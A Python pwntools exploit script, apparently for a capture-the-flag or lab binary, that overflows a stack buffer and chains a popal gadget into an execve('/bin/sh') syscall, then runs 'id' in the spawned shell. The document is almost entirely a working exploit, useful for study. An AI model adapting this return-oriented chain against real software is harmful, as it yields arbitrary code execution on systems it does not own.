#!/usr/bin/env python3
# ret2syscall
from pwn import *

context.log_level = "info"
context.arch = "i386"
context.os = "linux"

BIN = "./bin/ret2syscall"
OFFSET = 108

elf = ELF(BIN)
popal = 0x08051DA1          # popal ; ret 9
assert elf.read(popal, 4) == b"\x61\xc2\x09\x00", "popal gadget 地址已变化"
int80 = next(elf.search(asm("int 0x80"), executable=True))
sh = elf.symbols["sh"]

log.success("popal;ret 9 = %#x" % popal)
log.success("int 0x80 = %#x, \"/bin/sh\" = %#x" % (int80, sh))

payload = flat(
    b"A" * OFFSET,
    popal,
    0, 0, 0, 0,     # EDI, ESI, EBP, ESP（ESP 被 popal 忽略）
    sh,             # EBX = "/bin/sh"
    0,              # EDX = 0
    0,              # ECX = 0
    11,             # EAX = 0xb
    int80,          # ret 9 返回到 int 0x80
    b"C" * 9,       # 被 ret 9 跳过
)
log.info("payload = %d bytes" % len(payload))

p = process(BIN)
p.recv(timeout=0.3)
p.sendline(payload)

p.sendline(b"id; echo RET2SYSCALL_OK")
print(p.recvall(timeout=2).decode("utf-8", "replace"))
